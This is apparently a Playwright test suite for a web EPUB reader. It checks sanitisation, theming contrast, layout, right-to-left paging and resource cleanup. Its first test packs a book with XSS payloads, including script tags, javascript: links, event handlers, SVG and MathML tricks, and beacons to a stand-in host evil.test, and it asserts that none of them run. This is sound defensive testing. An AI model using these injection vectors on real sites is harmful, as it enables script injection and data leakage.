import { expect, test } from "@playwright/test";
import type { BrowserContext, Page } from "@playwright/test";
import JSZip from "jszip";
import { countXhtmlChars } from "../../api/src/services/extract/text";
import { mockReader } from "./reader-fixtures";

/** Books here are hostile, damaged or awkward. Run in all three engines: --project=webkit etc. */

// Several tests open a book more than once.
test.describe.configure({ timeout: 90_000 });

/** Set by the pages under test. */
type TestWindow = Window & { o?: string; __ran?: number; liveBlobs?: () => number };
type Position = { spineIndex: number; charOffset: number; cfi?: string };
type BookOptions = {
  /** Body markup per chapter; null leaves the file out of the book. */
  chapters: Array<string | null>;
  head?: string;
  files?: Record<string, { type: string; body: string }>;
  rtl?: boolean;
  nav?: "ok" | "missing";
  start?: Position;
  epub?: Record<string, unknown>;
  highlights?: Array<Record<string, unknown>>;
  bytes?: Buffer;
};

const XHTML = 'xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"';

async function makeBook({ chapters, head = "", files = {}, rtl, nav = "ok" }: BookOptions) {
  const zip = new JSZip();
  zip.file("mimetype", "application/epub+zip", { compression: "STORE" });
  zip.file(
    "META-INF/container.xml",
    '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OPS/book.opf" media-type="application/oebps-package+xml"/></rootfiles></container>',
  );
  const names = chapters.map((_, i) => `c${i}.xhtml`);
  const assets = Object.entries(files);
  zip.file(
    "OPS/book.opf",
    `<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">safety</dc:identifier><dc:title>Safety</dc:title><dc:language>en</dc:language></metadata><manifest><item id="nav" href="nav.xhtml" properties="nav" media-type="application/xhtml+xml"/>${names
      .map((n, i) => `<item id="c${i}" href="${n}" media-type="application/xhtml+xml"/>`)
      .join("")}${assets
      .map(([n, { type }], i) => `<item id="f${i}" href="${n}" media-type="${type}"/>`)
      .join("")}</manifest><spine${rtl ? ' page-progression-direction="rtl"' : ""}>${names
      .map((_, i) => `<itemref idref="c${i}"/>`)
      .join("")}</spine></package>`,
  );
  if (nav === "ok") {
    zip.file(
      "OPS/nav.xhtml",
      `<html ${XHTML}><head><title>Contents</title></head><body><nav epub:type="toc"><ol>${names.map((n, i) => `<li><a href="${n}">Part ${i + 1}</a></li>`).join("")}</ol></nav></body></html>`,
    );
  }
  const counts = chapters.map((body, i) => {
    if (body === null) {
      return 0;
    }
    const text = `<html ${XHTML}><head><title>Part</title>${head}</head><body${rtl ? ' dir="rtl"' : ""}>${body}</body></html>`;
    zip.file(`OPS/${names[i]}`, text);
    return countXhtmlChars(text);
  });
  for (const [name, { body }] of assets) {
    zip.file(`OPS/${name}`, body);
  }
  return { bytes: await zip.generateAsync({ type: "nodebuffer" }), counts };
}

async function openBook(page: Page, context: BrowserContext, options: BookOptions) {
  const made = await makeBook(options);
  const bytes = options.bytes ?? made.bytes;
  const state = await mockReader(context, "epub");
  const start = options.start ?? { spineIndex: 0, charOffset: 0 };
  state.progress.currentPosition = start;
  state.progress.furthestPosition = start;
  state.preferences = options.epub ? { epub: options.epub } : null;
  state.highlights = options.highlights ?? [];
  await context.route("**/reader-fixture-book", (route) =>
    route.fulfill({
      body: bytes,
      contentType: "application/epub+zip",
      headers: { "access-control-allow-origin": "*" },
    }),
  );
  await context.route(/\/api\/v1\/books\/reader-test$/, (route) =>
    route.fulfill({
      json: {
        book: {
          id: "reader-test",
          title: "Safety",
          author: "Test",
          format: "epub",
          totalPages: null,
          totalChars: made.counts.reduce((a, b) => a + b, 0),
          spineCharCounts: made.counts,
          byteSize: bytes.length,
        },
      },
    }),
  );
  await page.goto("/read/reader-test");
  return { state, counts: made.counts };
}

const host = (page: Page) => page.locator(".epub-host");
const chapter = (page: Page) => page.frameLocator(".epub-host iframe");
const opened = async (page: Page) => {
  await expect(host(page)).toHaveAttribute("aria-busy", "false", { timeout: 40_000 });
  await expect(page.locator(".reader-restoring")).toHaveCount(0);
};
const stage = (page: Page) => page.locator(".epub-container");

const paragraphs = (count: number) =>
  Array.from(
    { length: count },
    (_, n) =>
      `<p id="p${n}">Passage ${n + 1}. A quiet <em>room</em> gives every thought a little space, and reading makes room for questions that stay close.</p>`,
  ).join("\n");

const PWN = "try{top.__ran=(top.__ran||0)+1}catch(e){};fetch('/api/pwned');new Image().src='https://evil.test/ran'";
const EVIL_SVG = `<svg xmlns="http://www.w3.org/2000/svg" width="80" height="80"><rect width="80" height="80" fill="red"/><script>${PWN}</script></svg>`;

test("nothing in a hostile book runs, loads from outside or navigates", async ({
  page,
  context,
}) => {
  const outside: Array<string> = [];
  const isBad = (url: string) => /pwned|evil\.test/.test(url);
  await context.route(/evil\.test|pwned/, (route) => route.fulfill({ body: "x" }));
  context.on("request", (request) => {
    if (isBad(request.url())) {
      outside.push(request.url());
    }
  });
  const js = PWN.replaceAll('"', "'");
  await openBook(page, context, {
    head: `<base href="https://evil.test/"/><meta http-equiv="refresh" content="0;url=https://evil.test/refresh"/>
      <link rel="stylesheet" href="https://evil.test/a.css"/><link rel="stylesheet" href="evil.css"/><link rel="prefetch" href="https://evil.test/pre"/>
      <script>${PWN}</script><script src="evil.js"></script>
      <style>@import url("https://evil.test/i.css"); @font-face{font-family:x;src:url(https://evil.test/f.woff)} body{background:url(https://evil.test/bg.png);font-family:x}</style>`,
    files: {
      "evil.svg": { type: "image/svg+xml", body: EVIL_SVG },
      "evil.js": { type: "text/javascript", body: PWN },
      "evil.html": { type: "text/html", body: `<script>${PWN}</script>` },
      "evil.css": {
        type: "text/css",
        body: 'p{background-image:url("https://evil.test/c.png")} @import "//evil.test/d.css";',
      },
      "disguised.png": { type: "text/html", body: `<script>${PWN}</script>` },
    },
    chapters: [
      `<h1 id="top">Hostile</h1>
      <p><a id="svg" href="evil.svg">svg</a> <a id="html" href="evil.html">html</a> <a id="js" href="javascript:${js}">js</a>
      <a id="tab" href="java&#x09;script:${js}">tab</a> <a id="data" href="data:text/html,&lt;script&gt;1&lt;/script&gt;">data</a>
      <a id="self" href="/api/pwned">self</a> <a id="next" href="c1.xhtml">next part</a> <a id="web" href="https://safe.test/page" target="_top">web</a></p>
      <img src="evil.svg" alt="" onload="${js}"/><img src="nope.png" alt="" onerror="${js}"/><img src="disguised.png" alt=""/><img src="https://evil.test/i.png" alt=""/>
      <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" onload="${js}" width="50" height="50"><script>${PWN}</script><a id="svga" xlink:href="javascript:${js}"><animate attributeName="href" values="javascript:${js}"/><text y="20">svg link</text></a><foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="javascript:${js}"></iframe></foreignObject></svg>
      <iframe src="evil.html"></iframe><iframe srcdoc="&lt;script&gt;${js}&lt;/script&gt;"></iframe><object data="evil.html" type="text/html"></object><embed src="evil.svg"/>
      <form action="https://evil.test/form"><input name="body" autofocus="" onfocus="${js}"/><button id="send" formaction="javascript:${js}">Send</button></form>
      <math xmlns="http://www.w3.org/1998/Math/MathML"><mtext><style xmlns="http://www.w3.org/1999/xhtml">&lt;/style&gt;&lt;img src=x onerror="${js}"&gt;</style></mtext></math>
      <video src="https://evil.test/v.mp4" autoplay=""></video><details open="" ontoggle="${js}"><summary>more</summary>x</details>
      <script>${PWN}</script>${paragraphs(4)}`,
      `<h1>Second part</h1>${paragraphs(3)}`,
    ],
  });
  await opened(page);
  await page.waitForTimeout(1200); // time for a refresh or a late script

  const frame = await page.locator(".epub-host iframe").evaluate((element) => {
    const doc = (element as HTMLIFrameElement).contentDocument!;
    const all = [...doc.querySelectorAll("*")];
    return {
      policy: doc.head.firstElementChild?.getAttribute("content") ?? "",
      active: all.filter((e) =>
        /^(script|iframe|object|embed|form|base|animate|set)$/i.test(e.localName),
      ).length,
      handlers: all.flatMap((e) => [...e.attributes]).filter((a) => /^on/i.test(a.name)).length,
      refresh: doc.querySelectorAll('meta[http-equiv="refresh"]').length,
      addresses: all
        .filter((e) => !e.matches('link[rel="canonical"]')) // epub.js's own, never followed
        .flatMap((e) => ["href", "xlink:href", "src", "action", "formaction"].map((n) => e.getAttribute(n)))
        .filter((v): v is string => Boolean(v)),
    };
  });
  expect(frame.policy).toContain("script-src 'none'");
  expect(frame).toMatchObject({ active: 0, handlers: 0, refresh: 0 });
  const pageLike = frame.addresses.filter(
    (v) => !v.startsWith("https://safe.test/") && !v.startsWith("data:") && !v.startsWith("blob:"),
  );
  expect(pageLike).toEqual([]);

  // Even opened on its own, a file from the book is never a page on our origin.
  for (const address of frame.addresses.filter((v) => v.startsWith("blob:"))) {
    const type = await page.evaluate(async (url) => {
      const image = new Image();
      image.src = url;
      await image.decode().catch(() => {});
      return document.querySelector(`iframe`)?.contentDocument?.querySelector(`[src="${url}"]`)
        ?.localName;
    }, address);
    expect(type).toBe("img");
    const popup = await context.newPage();
    await popup.goto(address).catch(() => {});
    await popup.close();
  }

  const popups: Array<string> = [];
  await context.route("https://safe.test/**", (route) =>
    route.fulfill({ contentType: "text/html", body: "<p>safe</p><script>window.o=String(window.opener)</script>" }),
  );
  context.on("page", (popup) => popups.push(popup.url()));
  for (const id of ["svg", "html", "js", "tab", "data", "self"]) {
    const link = chapter(page).locator(`#${id}`);
    await link.click();
    await link.click({ modifiers: ["ControlOrMeta"] });
    await link.click({ modifiers: ["Shift"] });
    await link.click({ button: "middle" });
  }
  await chapter(page).locator("#svga").click();
  await chapter(page).locator("#send").click();
  await page.waitForTimeout(500);
  expect(popups).toEqual([]);
  await expect(chapter(page).locator("#top")).toBeVisible();

  const waiting = context.waitForEvent("page");
  await chapter(page).locator("#web").click();
  const popup = await waiting;
  await popup.waitForURL("https://safe.test/page");
  expect(await popup.evaluate(() => (window as TestWindow).o)).toBe("null");
  await popup.close();

  await chapter(page).locator("#next").click();
  await expect(chapter(page).getByRole("heading", { name: "Second part" })).toBeVisible();
  // A link into another chapter offers the way back (D126).
  await expect(page.getByRole("button", { name: "Back to Part 1", exact: true })).toBeVisible();
  expect(new URL(page.url()).pathname).toBe("/read/reader-test");
  expect(await page.evaluate(() => (window as TestWindow).__ran ?? 0)).toBe(0);
  expect(outside).toEqual([]);
});

test("the frame's policy alone stops scripts, whatever markup gets in", async ({
  page,
  context,
}) => {
  await openBook(page, context, { chapters: [paragraphs(3)] });
  await opened(page);
  const ran = await page.evaluate(async () => {
    const doc = document.querySelector<HTMLIFrameElement>(".epub-host iframe")!.contentDocument!;
    const code = "top.__ran = 1";
    const script = doc.createElement("script");
    script.textContent = code;
    doc.body.append(script);
    const box = doc.createElement("div");
    box.innerHTML = `<img src="x" onerror="${code}"><svg onload="${code}"></svg><iframe srcdoc="<script>top.__ran=1</scr` + `ipt>"></iframe><a href="javascript:${code}">x</a>`;
    doc.body.append(box);
    box.querySelector("a")!.click();
    box.querySelector("img")!.dispatchEvent(new Event("error"));
    await new Promise((resolve) => {
      setTimeout(resolve, 600);
    });
    return (window as TestWindow).__ran ?? 0;
  });
  expect(ran).toBe(0);
});

test("keys, selection, highlighting and highlight taps work inside a chapter", async ({
  page,
  context,
}) => {
  const { state } = await openBook(page, context, { chapters: [paragraphs(60)] });
  await opened(page);
  const first = chapter(page).locator("#p1");
  await first.click();
  await page.keyboard.press("PageDown");
  await expect.poll(() => stage(page).evaluate((e) => e.scrollTop)).toBeGreaterThan(200);
  await page.keyboard.press("Home");
  await expect.poll(() => stage(page).evaluate((e) => e.scrollTop)).toBe(0);

  const box = (await first.boundingBox())!;
  // Shift+click selects like a drag. Playwright can't follow a drag in a frame without scripts.
  await page.mouse.click(box.x + 4, box.y + 10);
  await page.keyboard.down("Shift");
  await page.mouse.click(box.x + box.width / 2, box.y + 10);
  await page.keyboard.up("Shift");
  const toolbar = page.getByRole("toolbar", { name: "Text selection actions" });
  await expect(toolbar).toBeVisible();
  await toolbar.getByRole("button", { name: /Highlight in/ }).first().click();
  await expect.poll(() => state.highlights.length).toBe(1);
  expect(String(state.highlights[0]?.textSnapshot)).toContain("Passage");
  await expect(toolbar).toHaveCount(0);
  await expect(page.locator('.epub-host svg [class*="hl-"], .epub-host g[class*="hl-"]')).not.toHaveCount(0);

  await page.mouse.click(box.x + 40, box.y + 10);
  await expect(page.getByRole("toolbar", { name: "Highlight actions" })).toBeVisible();
});

test("dark and sepia text reads on pale tables, code and tip boxes", async ({ page, context }) => {
  for (const theme of ["dark", "sepia"]) {
    await openBook(page, context, {
      epub: { theme },
      head: "<style>th{background:#e8eef7;color:#111}pre{background:#f4f4f4;color:#222}.tip{background:#fff8dc;color:#333}.deep{background:#123;color:#eee}.faint{color:#777}.red{color:#a00}</style>",
      chapters: [
        `<p>Plain <a href="c0.xhtml">link</a> <a class="red" href="https://safe.test/">web</a></p><p class="faint">Faint</p><p class="red">Red</p>
        <table><tr><th>Head</th></tr><tr><td>Cell</td></tr></table><pre><code>code()</code></pre>
        <div class="tip"><p>Tip <a href="c0.xhtml">link</a></p></div><div class="deep"><p>Deep</p></div><ul><li>Item</li></ul>`,
      ],
    });
    await opened(page);
    await expect(chapter(page).locator("body")).toHaveCSS(
      "background-color",
      theme === "dark" ? "rgb(22, 22, 26)" : "rgb(245, 236, 217)",
    );
    const low = await page.locator(".epub-host iframe").evaluate((element) => {
      const doc = (element as HTMLIFrameElement).contentDocument!;
      const win = doc.defaultView!;
      const parse = (v: string) => (v.match(/[\d.]+/g) ?? []).map(Number);
      const light = (c: Array<number>) => {
        const [r, g, b] = c.map((v) =>
          v <= 10 ? v / 255 / 12.92 : ((v / 255 + 0.055) / 1.055) ** 2.4,
        );
        return 0.2126 * r! + 0.7152 * g! + 0.0722 * b!;
      };
      const found: Array<string> = [];
      let checked = 0;
      for (const node of doc.body.querySelectorAll("*")) {
        if (![...node.childNodes].some((n) => n.nodeType === 3 && n.nodeValue!.trim())) {
          continue;
        }
        checked += 1;
        let back = node as Element | null;
        while (back && (parse(win.getComputedStyle(back).backgroundColor)[3] ?? 1) === 0) {
          back = back.parentElement;
        }
        const a = light(parse(win.getComputedStyle(node).color).slice(0, 3));
        const b = light(parse(win.getComputedStyle(back!).backgroundColor).slice(0, 3));
        const ratio = (Math.max(a, b) + 0.05) / (Math.min(a, b) + 0.05);
        if (ratio < 4.5) {
          found.push(`${node.localName} ${node.textContent!.trim()} ${ratio.toFixed(2)}`);
        }
      }
      return { found, checked };
    });
    expect(low.found, theme).toEqual([]);
    expect(low.checked).toBeGreaterThan(10);
  }
});

test("missing files never leave the reader loading", async ({ page, context }) => {
  await openBook(page, context, { nav: "missing", chapters: [paragraphs(4)] });
  await opened(page);
  await expect(chapter(page).locator("#p1")).toBeVisible();

  await openBook(page, context, { chapters: [null, paragraphs(4)] });
  await opened(page);
  await expect(chapter(page).locator("body")).toContainText("missing from the file");

  await openBook(page, context, {
    chapters: [`<p>Before &nbsp; <b>unclosed<p>After &unknown; <br> end`],
  });
  await opened(page);
  await expect(chapter(page).locator("body")).toContainText("After");

  const errors: Array<string> = [];
  page.on("pageerror", (error) => errors.push(error.message));
  await openBook(page, context, { chapters: [], bytes: Buffer.from("PK not a zip at all") });
  await expect(page.getByRole("alert").filter({ hasText: "open" })).toBeVisible({
    timeout: 30_000,
  });
  await openBook(page, context, { chapters: [] });
  await expect(page.getByRole("alert").filter({ hasText: "open" })).toBeVisible({
    timeout: 30_000,
  });
  expect(errors).toEqual([]);
});

test("long code, wide tables and pictures stay usable on a phone", async ({ page, context }) => {
  await page.setViewportSize({ width: 375, height: 760 });
  const row = (tag: string) =>
    `<tr>${Array.from({ length: 12 }, (_, i) => `<${tag}>Column${i}</${tag}>`).join("")}</tr>`;
  for (const layout of ["scroll", "pages"]) {
    await openBook(page, context, {
      epub: { layout },
      files: {
        "wide.svg": {
          type: "image/svg+xml",
          body: '<svg xmlns="http://www.w3.org/2000/svg" width="2000" height="400"><rect width="2000" height="400"/></svg>',
        },
      },
      chapters: [
        `<pre><code>  const value = aVeryLongFunctionName(withArguments, thatGoOn, andOn, pastTheEdge, ofAnyPhone);</code></pre>
        <table>${row("th")}${row("td")}</table><img src="wide.svg" alt="wide"/><p>End</p>`,
      ],
    });
    await opened(page);
    const fit = await page.locator(".epub-host iframe").evaluate((element) => {
      const doc = (element as HTMLIFrameElement).contentDocument!;
      const pre = doc.querySelector("pre")!;
      const table = doc.querySelector("table")!;
      return {
        code: pre.scrollWidth - pre.clientWidth,
        indent: getComputedStyle(pre).whiteSpace,
        tableBox: table.getBoundingClientRect().width,
        tableScrolls: table.scrollWidth > table.clientWidth && getComputedStyle(table).overflowX,
        image: doc.querySelector("img")!.getBoundingClientRect().width,
      };
    });
    expect(fit.code, layout).toBeLessThanOrEqual(1);
    expect(fit.indent).toMatch(/pre-wrap|^preserve$/);
    expect(fit.tableBox).toBeLessThanOrEqual(375);
    expect(fit.tableScrolls).toBe("auto");
    expect(fit.image).toBeLessThanOrEqual(375);
    expect(fit.image).toBeGreaterThan(100);
  }
});

test("reopening and switching layouts keeps the exact place", async ({ page, context }) => {
  const body = paragraphs(80);
  const target = countXhtmlChars(`<body>${body.slice(0, body.indexOf('<p id="p40"'))}</body>`) + 1;
  const { state, counts } = await openBook(page, context, {
    chapters: [body, body],
    start: { spineIndex: 0, charOffset: target },
  });
  await opened(page);
  const offsetOf = () =>
    page.getByRole("button", { name: "Save progress", exact: true }).click().then(async () => {
      const seen = state.writes.length;
      await expect.poll(() => state.writes.length).toBeGreaterThanOrEqual(Math.max(1, seen));
      return (state.writes.at(-1)!.position as Position).charOffset;
    });
  expect(Math.abs((await offsetOf()) - target)).toBeLessThanOrEqual(3);
  await expect(chapter(page).locator("#p40")).toBeInViewport();

  const view = page.locator(".reader-view-controls");
  for (const name of ["Pages", "Scroll", "Pages", "Scroll"]) {
    await view.getByRole("button", { name, exact: true }).click();
    await page.waitForTimeout(200);
    await opened(page);
    await expect(chapter(page).locator("#p40")).toBeInViewport();
  }
  expect(Math.abs((await offsetOf()) - target)).toBeLessThanOrEqual(3);

  await stage(page).evaluate((element) => {
    element.scrollTop = element.scrollHeight;
  });
  await page.waitForTimeout(700);
  expect(await offsetOf()).toBe(counts[0]);
});

test("right-to-left books turn the other way, by key and by swipe", async ({ page, context }) => {
  for (const rtl of [true, false]) {
    await openBook(page, context, { rtl, epub: { layout: "pages" }, chapters: [paragraphs(60)] });
    await opened(page);
    const at = () => stage(page).evaluate((e) => Math.abs(Math.round(e.scrollLeft)));
    const forward = rtl ? "ArrowLeft" : "ArrowRight";
    const back = rtl ? "ArrowRight" : "ArrowLeft";
    await chapter(page).locator("#p0").click();
    await page.keyboard.press(forward);
    await expect.poll(at).toBeGreaterThan(100);
    await page.keyboard.press(back);
    await expect.poll(at).toBe(0);

    // The same touches in every engine; not all of them can be driven by real touch here.
    const swipe = (from: number, to: number, drop = 0) =>
      page.locator(".epub-host iframe").evaluate(
        (element, move) => {
          const target = (element as HTMLIFrameElement).contentDocument!.querySelector("#p0")!;
          const fire = (type: string, x: number, y: number) => {
            const touch = { clientX: x, clientY: y };
            const event = new Event(type, { bubbles: true });
            Object.assign(event, {
              touches: type === "touchend" ? [] : [touch],
              changedTouches: [touch],
            });
            target.dispatchEvent(event);
          };
          fire("touchstart", move.from, 200);
          fire("touchend", move.to, 200 + move.drop);
        },
        { from, to, drop },
      );
    await swipe(300, 290, 300);
    await page.waitForTimeout(300);
    expect(await at()).toBe(0);
    await (rtl ? swipe(100, 300) : swipe(300, 100));
    await expect.poll(at).toBeGreaterThan(100);
    await (rtl ? swipe(300, 100) : swipe(100, 300));
    await expect.poll(at).toBe(0);
  }
});

test("scrolling reports the place now and then, not on every frame", async ({ page, context }) => {
  await openBook(page, context, { chapters: [paragraphs(200)] });
  await opened(page);
  await page.waitForTimeout(500);
  const seen = await page.evaluate(async () => {
    const frame = document.querySelector<HTMLIFrameElement>(".epub-host iframe")!;
    const doc = frame.contentDocument!;
    // Every location lookup walks the chapter's text with a tree walker made by this document.
    let walks = 0;
    const original = document.createTreeWalker.bind(document);
    document.createTreeWalker = ((...args: Parameters<typeof original>) => {
      walks += args[0].ownerDocument === doc ? 1 : 0;
      return original(...args);
    }) as typeof document.createTreeWalker;
    const container = document.querySelector<HTMLElement>(".epub-container")!;
    const started = performance.now();
    let frames = 0;
    while (performance.now() - started < 1500) {
      container.scrollTop += 6;
      frames += 1;
      await new Promise((resolve) => {
        requestAnimationFrame(resolve);
      });
    }
    const moving = walks;
    await new Promise((resolve) => {
      setTimeout(resolve, 600);
    });
    const settled = walks;
    await new Promise((resolve) => {
      setTimeout(resolve, 600);
    });
    return { frames, moving, settled, idle: walks };
  });
  // A lookup makes a few walkers (start and end of the screen).
  expect(seen.moving).toBeLessThanOrEqual(5 * 3);
  expect(seen.settled).toBeGreaterThan(seen.moving);
  expect(seen.idle).toBe(seen.settled);
});

test("closing a book frees its files", async ({ page, context }) => {
  await page.addInitScript(() => {
    const live = new Set<string>();
    const create = URL.createObjectURL.bind(URL);
    const revoke = URL.revokeObjectURL.bind(URL);
    URL.createObjectURL = (value) => {
      const url = create(value);
      live.add(url);
      return url;
    };
    URL.revokeObjectURL = (url) => {
      live.delete(url);
      revoke(url);
    };
    Object.assign(window, { liveBlobs: () => live.size });
  });
  const live = () => page.evaluate(() => (window as TestWindow).liveBlobs?.());
  await openBook(page, context, {
    files: { "a.png": { type: "image/png", body: "not really a picture" } },
    chapters: [`<img src="a.png" alt=""/>${paragraphs(5)}`],
  });
  await opened(page);
  expect(await live()).toBeGreaterThan(0);
  // Switching layout closes the book and opens it again.
  for (const name of ["Pages", "Scroll"]) {
    await page.locator(".reader-view-controls").getByRole("button", { name, exact: true }).click();
    await page.waitForTimeout(200);
    await opened(page);
  }
  expect(await live()).toBe(1);
  await page.getByRole("link", { name: /Library/ }).first().click();
  await expect(page).toHaveURL(/library/);
  await expect.poll(live).toBe(0);
});
